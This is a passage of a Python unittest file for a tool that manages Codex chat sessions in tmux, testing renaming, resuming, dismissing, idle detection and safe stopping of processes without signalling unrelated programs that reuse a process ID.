            (runs / f'{run}.json').write_text(json.dumps({'run': run, 'sid': sid, 'account': 'personal', 'status': 'stopped', 'ended': NOW - 9000 + i,
                                                          'created': NOW - 9000 + i, 'cwd': str(self.root / 'proj'), 'transcript': tp}))
        idx = h / 'session_index.jsonl'
        idx.write_text(json.dumps({'id': f'{149:08x}-0000-0000-0000-000000000000', 'thread_name': 'Flaky test fix'}) + '\n')

        def reads():
            n = len(_opened)
            rows = self.sb.codex_rows(NOW, alive=set())
            got = [Path(p).name for p in _opened[n:]]
            return rows, sum(p.startswith('rollout-') for p in got), got.count(idx.name)
        first, chats, names = reads()
        self.assertEqual((len(first), chats, names), (60, 60, 1))  # the 90 that aren't shown are not read
        self.assertEqual((first[0]['title'], first[1]['title']), ('Flaky test fix', 'Fix the tests'))
        self.assertEqual(reads(), (first, 0, 0))
        with open(h / 'sessions' / f'rollout-{first[5]["sid"]}.jsonl', 'a') as f:
            f.write(json.dumps({'timestamp': '2026-12-17T01:40:00.000Z', 'type': 'turn_context', 'payload': {'model': 'gpt-6'}}) + '\n')
        rows, chats, names = reads()
        self.assertEqual((chats, names), (1, 0))
        self.assertEqual(next(x for x in rows if x['sid'] == first[5]['sid'])['model'], 'gpt-6')
        with open(idx, 'a') as f:
            f.write(json.dumps({'id': first[1]['sid'], 'thread_name': 'Second'}) + '\n')
        rows, chats, names = reads()
        self.assertEqual((chats, names, next(x for x in rows if x['sid'] == first[1]['sid'])['title']), (0, 1, 'Second'))

    def test_codex_resume_keeps_indentation_and_outer_blank_lines(self):
        text = '\n    def run():\n        pass\n\n'
        rec = dict(sid=SID_X, account='personal', cwd=str(self.tmp))
        req = dict(sid=SID_X, relaunch=True, prompt=text, queue_if_busy=True)
        with mock.patch.object(self.sb, 'codex_running', return_value=False), \
                mock.patch.object(self.sb, 'any_account', return_value={'id': 'personal'}), \
                mock.patch.object(self.sb, 'codex_ext_open', return_value=False), \
                mock.patch.object(self.sb, 'codex_launch') as launch:
            self.sb.rpc_codex('resume', req, NOW, rec, alive=set())
            self.assertEqual(self.sb.codex_argv(launch.call_args.args[0], 'codex')[-1], text)

    def test_a_new_turn_during_delivery_never_gets_stopped(self):
        req = dict(sid=SID_X, relaunch=True, prompt='Next', queue_if_busy=True)
        for status in ('busy', 'waiting'):
            with mock.patch.object(self.sb, 'codex_running', return_value=True), \
                    mock.patch.object(self.sb, 'codex_status_now', return_value=status), \
                    mock.patch.object(self.sb, 'codex_stop_run') as stop:
                result = self.sb.rpc_codex('resume', req, NOW, dict(sid=SID_X), alive=set())
                self.assertEqual(result, dict(ok=True, still_busy=True, before_send=True))
                stop.assert_not_called()

    def test_a_chat_with_no_message_is_on_the_board_and_can_be_stopped(self):
        self.add()
        r = self.start(prompt='')
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        rows = self.sb.codex_rows(NOW, alive={run})
        self.assertEqual([(x['bg_id'], x['title'], x['status'], x['kind'], x['unsent']) for x in rows],
                         [(run, 'New Codex chat', 'idle', 'background', True)])
        sid = rows[0]['sid']
        self.assertTrue(self.sb.SID_RE.fullmatch(sid))
        self.assertTrue(self.sb.rpc_codex('resume', {'sid': sid}, NOW, self.sb.codex_find(sid), runner=self.run)['ok'])  # it runs
        self.assertEqual(self.run.alive, {run})
        for req in ({'relaunch': True}, {'fork': True}):
            with self.assertRaises(ValueError):  # Codex has nothing under that id
                self.sb.rpc_codex('resume', dict(req, sid=sid), NOW, self.sb.codex_find(sid), runner=self.run)
        self.sb.rpc_codex('rename', {'sid': sid, 'name': 'Tests'}, NOW, self.sb.codex_find(sid), runner=self.run)
        self.assertEqual(self.sb.codex_rows(NOW, alive={run})[0]['title'], 'Tests')
        self.assertTrue(self.sb.rpc_codex('stop', {'sid': sid}, NOW, self.sb.codex_find(sid), runner=self.run)['ok'])
        self.assertTrue(self.sb.codex_run_get(run)['ended'])
        self.assertEqual(self.sb.codex_rows(NOW, alive=set()), [])  # nothing was said in it, so nothing is kept

    def test_the_first_message_gives_it_its_own_id(self):
        self.add()
        r = self.start(prompt='', name='Tests')
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        sid = self.sb.codex_rows(NOW, alive={run})[0]['sid']
        self.hook('SessionStart', run)
        row, = self.sb.codex_rows(NOW, alive={run})
        self.assertEqual((row['sid'], row['title'], row['bg_id'], row.get('unsent')), (SID_X, 'Tests', run, None))
        self.assertEqual(self.sb.codex_find(sid)['sid'], SID_X)  # an app that still has the old one gets the chat

    def test_a_name_given_before_the_first_message_stays_and_can_be_cleared(self):
        self.add()
        r = self.start(prompt='')
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        title = lambda: self.sb.codex_rows(NOW, alive={run})[0]['title']
        rename = lambda sid, name: self.assertTrue(self.sb.rpc({'verb': 'rename', 'sid': sid, 'name': name}, NOW, agents=[])['ok'])
        old = self.sb.codex_rows(NOW, alive={run})[0]['sid']
        rename(old, 'Tests')
        rename(old, '')
        self.assertEqual(title(), 'New Codex chat')
        rename(old, 'Tests')
        self.hook('SessionStart', run)
        self.assertEqual((self.sb.codex_rows(NOW, alive={run})[0]['sid'], title()), (SID_X, 'Tests'))
        rename(old, 'Later')  # an app that still has the old id
        self.assertEqual(title(), 'Later')
        rename(SID_X, '')
        self.assertEqual(title(), 'Codex chat')

    def test_the_first_id_of_a_chat_that_is_open_in_a_terminal_now(self):
        self.add()
        (self.chome('personal') / 'signed-in-marker').write_text('')
        self.sb.codex_program = lambda: {'pid': 4000, 'tty': True}
        self.sb.uptime_s = lambda: 9e6
        self.sb.claude_procs = lambda: self.procs(p4000=30)
        r = self.start(prompt='')
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        old = self.sb.codex_rows(NOW, alive={run})[0]['sid']
        self.hook('SessionStart', run)
        self.run.alive.clear()
        self.sb.codex_run_update(run, {'ended': NOW - 1, 'status': 'stopped'})
        self.hook('SessionStart')  # opened again in the user's own terminal
        started = len([c for c in self.run.calls if 'new-session' in c[0]])
        for sid in (SID_X, old):  # an app may still have the old one
            with self.subTest(sid), self.assertRaisesRegex(ValueError, 'open in a terminal'):
                self.sb.rpc_codex('resume', {'sid': sid}, NOW + 5, self.sb.codex_find(sid, NOW + 5), runner=self.run)
        self.assertEqual(len([c for c in self.run.calls if 'new-session' in c[0]]), started, 'no second Codex on the chat')

    def test_the_first_id_stays_with_its_chat_after_new(self):
        self.add()
        r = self.start(prompt='')
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        old = self.sb.codex_rows(NOW, alive={run})[0]['sid']
        sid_z = SID_X[:-1] + ('0' if SID_X[-1] != '0' else '1')
        for sid in (SID_X, SID_Y, sid_z):  # the first message, then /new twice
            self.hook('SessionStart', run, session_id=sid)
        self.assertTrue(self.sb.rpc({'verb': 'rename', 'sid': old, 'name': 'First'}, NOW, agents=[])['ok'])
        self.assertEqual({x['sid']: x['title'] for x in self.sb.codex_rows(NOW, alive={run})},
                         {SID_X: 'First', SID_Y: 'Codex chat', sid_z: 'Codex chat'})

    def test_a_start_with_a_message_waits_a_moment_for_its_id(self):
        self.add()
        r = self.start()
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        self.assertEqual(self.sb.codex_rows(NOW + 5, alive={run}), [])
        self.assertEqual(self.sb.codex_rows(NOW + 30, alive={run})[0]['title'], 'Fix the tests')

    def test_the_server_keeps_no_history_of_a_stand_in(self):
        t = features.Threads.__new__(features.Threads)
        t.lock, t.chats, t._version, t._row_version, t._dirty, t.mem = threading.RLock(), {}, 0, 0, False, type('M', (), {'open': lambda self: True})()
        t.app = type('A', (), {'clock': staticmethod(lambda: NOW)})()
        row = {'sid': SID_X, 'title': 'New Codex chat', 'active': NOW, 'started': NOW}
        t.observe([{'name': 'desk', 'sessions': [dict(row, unsent=True), dict(row, sid=SID_Y)]}], save=False)
        self.assertEqual(list(t.chats), [f'desk/{SID_Y}'])

    def test_verbs_on_a_codex_chat(self):
        self.add()
        r = self.start()
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        self.hook('SessionStart', run)
        self.hook('UserPromptSubmit', run, prompt='x')
        rec = self.sb.codex_find(SID_X)
        self.assertTrue(self.sb.rpc_codex('busy', {'sid': SID_X}, NOW, rec, runner=self.run)['live'])
        with self.assertRaises(self.sb.RpcError):
            self.sb.rpc_codex('stop', {'sid': SID_X, 'if_idle': True}, NOW, rec, runner=self.run)
        with self.assertRaises(ValueError):
            self.sb.rpc_codex('keep', {'sid': SID_X}, NOW, rec, runner=self.run)
        self.assertEqual(self.sb.rpc_codex('rename', {'sid': SID_X, 'name': 'Tests'}, NOW, rec, runner=self.run)['name'], 'Tests')
        self.assertTrue(self.sb.rpc_codex('stop', {'sid': SID_X}, NOW, rec, runner=self.run)['ok'])
        self.assertIn(['kill-session', '-t', f'sb-{run}'], [c[0][-3:] for c in self.run.calls])
        self.assertNotIn(run, self.run.alive)
        r2 = self.sb.rpc_codex('resume', {'sid': SID_X}, NOW + 5, self.sb.codex_find(SID_X), runner=self.run)
        new = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r2["job"]}.result.json').read_text())
        self.assertNotEqual(new['bg_id'], run)
        self.assertEqual(new['sid'], SID_X)
        rec2 = self.sb.codex_run_get(new['bg_id'])
        self.assertEqual(self.sb.codex_argv(rec2, 'codex')[:2], ['codex', 'resume'])
        self.assertEqual(self.sb.codex_argv(rec2, 'codex')[-2:], ['--', SID_X])
        self.assertEqual(rec2['name'], 'Tests')
        rows = self.sb.codex_rows(NOW + 10, alive=self.run.alive)
        self.assertEqual([r['bg_id'] for r in rows], [new['bg_id']])  # one row a chat: its newest run

    def test_one_nobody_uses_is_put_to_sleep_and_every_doubt_leaves_it(self):
        """#645: the same questions an idle Claude chat is asked, on its own computer at the moment of the stop."""
        self.add()
        r = self.start()
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        tp = rollout(self.chome('personal') / 'sessions' / '2026' / '12' / '18' / f'rollout-x-{SID_X}.jsonl', SID_X, str(self.root / 'proj'))
        self.hook('SessionStart', run, transcript_path=tp)
        self.hook('UserPromptSubmit', run, prompt='x', transcript_path=tp)
        self.hook('Stop', run, transcript_path=tp)
        os.utime(tp, (NOW + 5, NOW + 5))
        self.sb.codex_run_update(run, {'pid': 4000, 'pid_at': None})
        rec, late = self.sb.codex_find(SID_X), NOW + 9000
        empty = '\x1b[1m\u203a\x1b[0m \x1b[2mAsk Codex to do anything\x1b[0m\n\n\x1b[2m  ? for shortcuts\x1b[0m\n'
        procs = {4000: {'ppid': 1, 'name': 'python3', 'age': 9000, 'mb': 20}, 4001: {'ppid': 4000, 'name': 'codex', 'age': 9000, 'mb': 400}}

        def why(rec=rec, now=late, procs=procs, screen=empty, clients='', code=0, burn=False, idle_s=1800, then=None):
            at = {'screen': screen, 'clients': clients}

            def tmux(argv, **kw):
                return subprocess.CompletedProcess(argv, code, at['screen' if 'capture-pane' in argv else 'clients'], '')

            def look(pids):  # it takes seconds, and then may have changed something
                if callable(then):
                    then()
                else:
                    at.update(then or {})
                return burn
            with mock.patch.object(self.sb, 'cpu_burning', look):
                return self.sb.codex_idle_refusal(rec, now, idle_s, alive={run}, procs=procs, runner=tmux)
        self.assertIsNone(why())
        shell = {**procs, 4002: {'ppid': 4001, 'name': 'bash', 'age': 50, 'mb': 2}}
        node = {**procs, 4002: {'ppid': 4001, 'name': 'node', 'age': 50, 'mb': 2}}
        # the tool servers in its settings are its own, with the shell that npx puts between; the same program doing something else isn't
        (self.chome('personal') / 'config.toml').write_text('model = "m"\n\n[mcp_servers.pages]\ncommand = "npx"\nargs = [\n  "-y",\n  "@made/pages",\n]\n'
                                                           "[mcp_servers.pages.env]\nA = \"b\"\n[mcp_servers.local]\ncommand = '/opt/tool'\n")
        tool = {**procs, 4002: {'ppid': 4001, 'name': 'node', 'age': 40, 'mb': 2}, 4003: {'ppid': 4002, 'name': 'sh', 'age': 40, 'mb': 2},
                4004: {'ppid': 4003, 'name': 'node', 'age': 40, 'mb': 2}, 4005: {'ppid': 4001, 'name': 'tool', 'age': 40, 'mb': 2},
                4006: {'ppid': 4001, 'name': 'python3', 'age': 40, 'mb': 2}}
        lines = {4001: ['codex', '-c', 'mcp_servers.switchboard.command="python3"', '-c', 'mcp_servers.switchboard.args=["/x/sb.py", "mcp"]'],
                 4002: ['npm exec @made/pages'], 4005: ['/opt/tool'], 4006: ['python3', '/x/sb.py', 'mcp']}
        for name, change, own in (('all in its settings', {}, True), ('another script', {4006: ['python3', '/x/dev.py']}, False),
                                  ('another package', {4002: ['npm', 'exec', '@made/other']}, False), ('one that does not say', {4005: None}, False)):
            with self.subTest(name), mock.patch.object(self.sb, '_cmdlines', lambda pids, c=change: {p: a for p, a in {**lines, **c}.items() if a and p in pids}):
                self.assertEqual(why(procs=tool) is None, own)
        settings, ran = self.chome('personal') / 'config.toml', lambda *a: (lambda pids: {4002: list(a)} if 4002 in pids else {})
        toml = lambda cmd, *a, more='': f'[mcp_servers.t]\ncommand = {json.dumps(cmd)}\nargs = [{", ".join(map(json.dumps, a))}{more}]\n'
        for text, argv, own in ((toml('/opt/tool', 'serve'), ('node', '/x/vite.js', 'serve'), False),
                                (toml('/opt/tool', '--port', '3000'), ('node', '/x/next', 'dev', '-p', '3000'), False),
                                (toml('/opt/tool', '.'), ('node', '/x/dev.js', '.'), False),
                                (toml('node', '/x/t.js', more=", # don't change\n"), ('node', '/x/dev.js'), False),
                                (toml('node', '/x/t.js', more=", # don't change\n"), ('node', '/x/t.js'), False),
                                (toml('node'), ('node', '/x/dev.js'), False),
                                (toml('npx', '-y', 'serve'), ('npm', 'run', 'serve'), False), (toml('npx', '-y', 'serve'), ('node', '/x/vite.js', 'serve'), False),
                                (toml('/opt/tool', 'serve'), ('node', '/opt/tool', 'serve', '--more'), False),
                                (toml('/opt/tool', 'serve'), ('node', '/opt/tool', 'serve'), True), (toml('/opt/tool', 'serve'), ('/opt/tool', 'serve'), True),
                                (toml('npx', '-y', 'pages'), ('node', '/usr/bin/npx', '-y', 'pages'), True), (toml('uvx', 'pages'), ('/x/uv', 'tool', 'uvx', 'pages'), True)):
            settings.write_text(text)
            with self.subTest(argv, settings=text), mock.patch.object(self.sb, '_cmdlines', ran(*argv)):
                self.assertEqual(why(procs=node) is None, own)
        unknown = dict(self.sb.codex_tail_info(tp), turn_open=None)
        for name, kw in (('used lately', {'now': NOW + 60}), ('a command runs', {'procs': shell}), ('no process list', {'procs': {}}),
                         ('its process is young', {'procs': {**procs, 4000: dict(procs[4000], age=60)}}),
                         ('something is typed', {'screen': empty.replace('\x1b[2mAsk Codex to do anything', 'half a thought')}),
                         ('a command that is no shell', {'procs': node}), ('one nobody knows the age of', {'procs': {**node, 4002: dict(node[4002], age=None)}}),
                         ('a second codex', {'procs': {**procs, 4002: {'ppid': 4001, 'name': 'codex', 'age': 50, 'mb': 2}}}),
                         ('no Codex under it', {'procs': {4000: procs[4000]}}),
                         ('typed in during the look', {'then': {'screen': empty.replace('\x1b[2mAsk Codex to do anything', 'half a thought')}}),
                         ('opened during the look', {'then': {'clients': '/dev/ttys004\n'}}),
                         ('a message during the look', {'then': lambda: self.sb.codex_run_update(run, {'prompt_at': late, 'status': 'busy'})}),
                         ('no box on the screen', {'screen': 'Pick one\n1. Yes\n'}), ('open in a terminal', {'clients': '/dev/ttys004\n'}),
                         ('tmux does not answer', {'code': 1}), ('it uses the processor', {'burn': True}), ('nobody can tell if it does', {'burn': None}),
                         ('nothing was sent in it', {'rec': dict(rec, unsent=True)}), ('it is the user\'s own', {'rec': dict(rec, ext=True)}),
                         ('its conversation is gone', {'rec': dict(rec, transcript=str(self.tmp / 'gone.jsonl'))})):
            with self.subTest(name):
                self.assertTrue(why(**kw))
                self.sb.codex_run_update(run, {k: rec.get(k) for k in ('prompt_at', 'status')})
        with mock.patch.object(self.sb, 'codex_tail_info', lambda tp: unknown):
            self.assertTrue(why(), 'nobody knows if a turn is open')
        self.assertIsNone(why())
        self.sb.codex_run_update(run, {'prompt_at': late})
        self.assertTrue(why(), 'a message came in during the look')

    def test_what_is_typed_in_its_box_is_seen_whatever_its_color(self):
        see = self.sb.codex_box_empty
        self.assertTrue(see('\u203a \x1b[2mhint\x1b[22m\n'))
        self.assertFalse(see('\u203a \x1b[38;5;2mtyped\x1b[0m\n'), 'the 2 in a color is not dim')
        self.assertFalse(see('\u203a old message\n\u203a first line\n  second line\n'))
        self.assertTrue(see('\u203a an old message\n\n\u203a \x1b[38;2;2;2;2;2mhint\n'), 'the last box counts')
        self.assertIsNone(see(''))

    def running(self):
        self.add()
        r = self.start()
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        self.hook('UserPromptSubmit', run, prompt='x')
        self.sb.CODEX_STOP_STEPS = (0.2, 5, 0.2)
        return run

    def test_a_chat_tmux_did_not_end_is_not_stopped_or_hidden(self):
        """kill-session said yes and the session is still there."""
        run = self.running()
        hidden = self.sb.paths()['state'] / 'dismissed.json'
        ask, real = [], self.run

        def stays(argv, **kw):
            ask.append(argv)
            r = real(argv, **kw)
            real.alive.add(run)
            return r
        for verb, kw in (('stop', {}), ('dismiss', {}), ('resume', {'relaunch': True})):
            with self.assertRaisesRegex(self.sb.RpcError, "Couldn't confirm that this Codex chat stopped"):
                self.sb.rpc_codex(verb, dict({'sid': SID_X}, **kw), NOW, self.sb.codex_find(SID_X), runner=stays)
            self.assertFalse(self.sb.codex_run_get(run).get('ended'), verb)
            self.assertNotIn(SID_X, self.sb._jdict(hidden), verb)
        self.assertFalse([x for x in ask if 'new-session' in x])
        out = self.sb.codex_budget_stop('personal', runner=stays)
        self.assertEqual((out['stopped'], [x['bg_id'] for x in out['failed']]), ([], [run]))
        self.assertTrue(self.sb.rpc_codex('dismiss', {'sid': SID_X}, NOW, self.sb.codex_find(SID_X), runner=self.run)['ok'])
        self.assertIn(SID_X, self.sb._jdict(hidden))
        self.assertTrue(self.sb.codex_run_get(run)['ended'])

    def test_a_dismissed_chat_is_hidden_after_its_stop(self):
        self.running()
        hidden, seen, real = self.sb.paths()['state'] / 'dismissed.json', [], self.run

        def look(argv, **kw):
            if 'kill-session' in argv:
                seen.append(SID_X in self.sb._jdict(hidden))
            return real(argv, **kw)
        self.sb.rpc_codex('dismiss', {'sid': SID_X}, NOW, self.sb.codex_find(SID_X), runner=look)
        self.assertEqual((seen, SID_X in self.sb._jdict(hidden)), ([False], True))

    def test_a_codex_that_outlives_its_terminal_is_ended_too(self):
        run = self.running()
        self.sb.codex_run_update(run, {'pid': 500})
        p, other = (subprocess.Popen([sys.executable, '-c', 'import time; time.sleep(60)']) for _ in range(2))
        t = threading.Thread(target=p.wait, daemon=True)
        t.start()
        try:
            self.sb.claude_procs = lambda: {500: {'ppid': 1, 'name': 'python3', 'age': 9}, os.getpid(): {'ppid': 1, 'name': 'python3', 'age': 9},
                                            p.pid: {'ppid': 500, 'name': '/opt/x/codex', 'age': 9},
                                            other.pid: {'ppid': 1, 'name': '/opt/x/codex', 'age': 9}}  # not this chat's
            self.assertTrue(self.sb.rpc_codex('stop', {'sid': SID_X}, NOW, self.sb.codex_find(SID_X), runner=self.run)['ok'])
            t.join(5)
            self.assertIsNotNone(p.returncode)
            self.assertIsNone(other.poll())
        finally:
            for q in (p, other):
                if q.returncode is None:
                    q.kill()
            other.wait()

    def shown(self, at=NOW + 60):
        return [r['sid'] for r in self.sb.codex_rows(at, alive=set(self.run.alive), procs=self.procs(p4000=30), up=9e6)]

    def test_a_hidden_chat_is_off_the_list_until_it_is_used_again(self):
        run = self.running()
        rpc = lambda verb, at: self.sb.rpc_codex(verb, {'sid': SID_X}, at, self.sb.codex_find(SID_X), runner=self.run)
        self.assertEqual(self.shown(), [SID_X])
        rpc('dismiss', NOW + 1)  # while it replies; its end is written down after the request
        self.sb.codex_run_update(run, {'ended': NOW + 7, 'hook_at': NOW + 7})
        self.assertEqual(self.shown(), [])
        self.assertTrue(rpc('resume', NOW + 100)['ok'])
        self.assertEqual(self.shown(NOW + 101), [SID_X])
        rpc('dismiss', NOW + 102)
        self.assertEqual(self.shown(NOW + 200), [])

    def test_a_hidden_chat_of_a_terminal_comes_back_with_its_next_message(self):
        self.add()
        self.sb.codex_program = lambda: {'pid': 4000, 'tty': True}
        for busy in (True, False):
            self.hook('UserPromptSubmit', prompt='hi')
            if not busy:
                self.hook('Stop')
            self.sb.rpc_codex('dismiss', {'sid': SID_X}, NOW + 1, self.sb.codex_find(SID_X), runner=self.run)
            self.assertEqual(self.shown(), [])
            ext = self.sb._codex_ext_path(SID_X)
            self.sb._jput(ext, dict(self.sb._jget(ext), status='idle', hook_at=NOW + 5))  # that turn's end
            self.assertEqual(self.shown(), [])
            self.sb._jput(ext, dict(self.sb._jget(ext), status='busy', hook_at=NOW + 9, prompt_at=NOW + 9))
            self.assertEqual(self.shown(), [SID_X])
            ext.unlink()

    def test_previous_boot_never_matches_even_at_the_same_uptime(self):
        sb = self.sb
        left = [[4000, 0, 'codex', sb.time.monotonic() - 30, 123, 'old']]
        procs = {4000: {'name': 'codex', 'age': 30}}
        with mock.patch.object(sb, '_boot_id', return_value='new'), mock.patch.object(sb, '_pid_alive', return_value=True), \
                mock.patch.object(sb, '_codex_ps', return_value=procs), mock.patch.object(sb.os, 'kill') as kill:
            sb._codex_signal(left, 15)
            kill.assert_not_called()
            self.assertEqual(sb.codex_left({'left': left}, procs), [])

    def test_stop_record_round_trips_through_an_older_helper(self):
        run = self.running()
        row = [4000, time.time() - 30, 'codex', time.monotonic() - 30, 123, 'boot']
        self.sb.codex_run_update(run, {'left': [row]})
        rec = self.sb.codex_run_get(run)
        (pid, at, name), = rec['left']  # 0.9.38
        self.assertEqual([pid, at, name], row[:3])
        with mock.patch.object(self.sb, '_pid_alive', return_value=True), \
                mock.patch.object(self.sb, '_boot_id', return_value='boot'), \
                mock.patch.object(self.sb, '_proc_start', return_value=123):
            self.assertEqual(self.sb.codex_left(rec, {4000: {'name': 'codex', 'age': 30}}), [row])
            rec['left'] = []
            self.assertEqual(self.sb.codex_left(rec), [])
            rec['left'] = [[5000, at, name]]
            self.assertEqual(self.sb.codex_left(rec, {5000: {'name': 'codex', 'age': 30}}), rec['left'])

    def test_a_codex_left_over_from_a_failed_stop_is_checked_again(self):
        """tmux's session is gone and Codex is not: the next try must not take tmux's word for it."""
        run = self.running()
        self.sb.codex_run_update(run, {'pid': 500})
        # The fake process survives every stop phase. Its PID and age
        # must not depend on real kernel records or the runner's speed.
        self.sb.CODEX_STOP_STEPS = (0, 0, 0)
        self.sb._boot_id = lambda: 'fake-boot'
        self.sb._proc_start = lambda pid: {500: 1, 4000: 2}.get(pid)
        there, told = {4000}, []
        real = self.sb._pid_alive
        self.sb._pid_alive = lambda p: p in there if p in (500, 4000) else real(p)
        up = self.procs(p500=30, p4000=30)
        up[500]['name'], up[4000]['ppid'] = 'python3', 500
        born = time.monotonic() - 30

        def current_procs():
            up[4000]['age'] = int(time.monotonic() - born)
            return up

        self.sb.claude_procs = current_procs
        kill = os.kill
        self.sb.os.kill = lambda p, sig: told.append(p) if p in (500, 4000) else kill(p, sig)
        self.addCleanup(setattr, self.sb.os, 'kill', kill)
        rpc = lambda verb, **kw: self.sb.rpc_codex(verb, dict({'sid': SID_X}, **kw), NOW + 1, self.sb.codex_find(SID_X), runner=self.run)
        hidden = self.sb.paths()['state'] / 'dismissed.json'
        for verb, kw in (('dismiss', {}), ('dismiss', {}), ('stop', {}), ('resume', {}), ('resume', {'relaunch': True})):
            with self.assertRaisesRegex(self.sb.RpcError, "Couldn't confirm that this Codex chat stopped"):
                rpc(verb, **kw)
            up.pop(500, None)  # the wrapper went with the session
            up[4000]['ppid'] = 1
            self.assertFalse(self.run.alive)
            self.assertNotIn(SID_X, self.sb._jdict(hidden))
            row, = self.sb.codex_rows(NOW + 90, alive=set(), procs=current_procs(), up=9e6)
            self.assertEqual(row['status'], 'busy')
        self.assertEqual(set(told), {4000})
        self.assertEqual(self.sb.codex_attach(self.sb.codex_run_get(run), execve=self.fail, runner=self.run), self.sb.TERM_LEFT)

        up[4000]['name'] = 'vim'  # Codex ended, and its number is another program's now
        told.clear()
        self.assertTrue(rpc('dismiss')['ok'])
        self.assertEqual((told, SID_X in self.sb._jdict(hidden)), ([], True))

    def test_a_stop_never_signals_another_program_with_that_number(self):
        """The number of a Codex that ended can be given to something else, also to another chat's Codex, at any moment."""
        kill, real, told = os.kill, self.sb._pid_alive, []
        self.sb._pid_alive = lambda p: p == 4000 or p != 500 and real(p)
        self.sb.os.kill = lambda p, sig: told.append(p) if p in (500, 4000) else kill(p, sig)
        self.addCleanup(setattr, self.sb.os, 'kill', kill)
        run = self.running()
        self.sb.CODEX_STOP_STEPS = (0.1, 0.1, 0.1)
        mine = {'ppid': 1, 'name': '/opt/x/codex', 'age': 30}
        wrapper = {500: {'ppid': 1, 'name': 'python3', 'age': 40}, os.getpid(): {'ppid': 1, 'name': 'python3', 'age': 9}}
        for what, now_there, signalled in (('the same one', mine, True),
                                           ('started later', dict(mine, age=5), False),
                                           ('another codex', dict(mine, name='/opt/y/codex'), False),
                                           ('another program', dict(mine, name='vim'), False),
                                           ('nobody can say', None, False)):
            with self.subTest(what):
                told.clear()
                self.run.alive.add(run)
                self.sb.codex_run_update(run, {'pid': 500, 'ended': None, 'status': 'busy', 'left': None})
                lists = [{**wrapper, 4000: dict(mine, ppid=500)}]  # when it is asked to stop, and from then on
                after = {**wrapper, 4000: now_there} if now_there else {}
                self.sb.claude_procs = lambda: lists.pop() if lists else after
                self.sb.codex_stop_run(run, self.run)
                self.assertEqual(set(told), {4000} if signalled else set())

    def test_the_wrappers_number_given_to_another_program_ends_nothing_there(self):
        """After its session is gone, or with another start or command, that number can be the user's own shell."""
        kill, real, told = os.kill, self.sb._pid_alive, []
        self.sb._pid_alive = lambda p: p == 4000 or p != 500 and real(p)
        self.sb.os.kill = lambda p, sig: told.append(p) if p in (500, 4000) else kill(p, sig)
        self.addCleanup(setattr, self.sb.os, 'kill', kill)
        run = self.running()
        self.sb.CODEX_STOP_STEPS = (0.1, 0.1, 0.1)
        start = self.sb.time.time() - 40
        here = {500: {'ppid': 1, 'name': '/bin/zsh', 'age': 40}, 4000: {'ppid': 500, 'name': 'codex', 'age': 30},
                os.getpid(): {'ppid': 1, 'name': 'python3', 'age': 9}}
        self.sb.claude_procs = lambda: here
        for what, session, rec, sure in (
                ('the session is gone', False, {}, True),
                ('the session is gone, and it looks the same', False, {'pid_at': start, 'pid_cmd': '/bin/zsh'}, True),
                ('another start', True, {'pid_at': start - 60, 'pid_cmd': '/bin/zsh'}, False),
                ('another command', True, {'pid_at': start, 'pid_cmd': 'python3'}, False)):
            with self.subTest(what):
                told.clear()
                self.run.alive = {run} if session else set()
                self.sb.codex_run_update(run, {'pid': 500, 'pid_at': None, 'pid_cmd': None, 'ended': None, 'left': None, **rec})
                self.assertEqual(self.sb.codex_stop_run(run, self.run), sure)
                self.assertEqual((told, bool(self.run.alive)), ([], session))  # not sure whose it is: nothing is ended
        self.run.alive = {run}
        self.sb.codex_run_update(run, {'pid': 500, 'pid_at': start, 'pid_cmd': '/bin/zsh', 'ended': None})
        self.sb.codex_stop_run(run, self.run)
        self.assertEqual(set(told), {4000})  # the wrapper it is: its codex is told to end

    def test_a_wall_clock_jump_still_stops_a_codex_chat_without_loosening_the_check(self):
        told, kill = [], self.sb.os.kill
        self.sb.os.kill = lambda p, sig: told.append(p) if p in (500, 4000) else kill(p, sig)
        self.addCleanup(setattr, self.sb.os, 'kill', kill)
        run = self.running()
        self.sb.CODEX_STOP_STEPS = (0.1, 0.1, 0.1)
        now_wall, now_mono = self.sb.time.time(), self.sb.time.monotonic()
        here = {500: {'ppid': 1, 'name': '/bin/zsh', 'age': 40}, 4000: {'ppid': 500, 'name': 'codex', 'age': 30},
                os.getpid(): {'ppid': 1, 'name': 'python3', 'age': 9}}
        self.sb.claude_procs = lambda: here
        # Written down before the clock jumped forward by an hour
        self.sb.codex_run_update(run, {'pid': 500, 'pid_at': now_wall - 40, 'pid_mono': now_mono - 40,
                                       'pid_cmd': '/bin/zsh', 'ended': None, 'left': None})
        # Jump wall clock +3600s; monotonic clock stays steady
        real_time = self.sb.time.time
        self.sb.time.time = lambda: real_time() + 3600
        self.addCleanup(setattr, self.sb.time, 'time', real_time)
        self.run.alive = {run}
        self.sb.codex_stop_run(run, self.run)
        self.assertEqual(set(told), {4000}, 'still stops the real codex child after a 1-hour wall clock jump')
        # A reused pid with a different monotonic age is still refused
        told.clear()
        self.run.alive = {run}
        self.sb.codex_run_update(run, {'pid': 500, 'pid_at': now_wall - 40, 'pid_mono': now_mono - 400,
                                       'pid_cmd': '/bin/zsh', 'ended': None, 'left': None})
        self.assertFalse(self.sb.codex_stop_run(run, self.run))
        self.assertEqual(told, [])

    def test_codex_identity_rejects_after_reboot_and_survives_sleep(self):
        now_wall, now_mono = self.sb.time.time(), self.sb.time.monotonic()
        # 1. After a Linux reboot (boot_id changed), neither _codex_same nor codex_left may fall through to mono/wall.
        with mock.patch.object(self.sb, '_boot_id', return_value='boot-2'), \
             mock.patch.object(self.sb, '_pid_alive', return_value=True):
            p = {'ppid': 1, 'name': 'codex', 'age': 20}
            self.assertFalse(
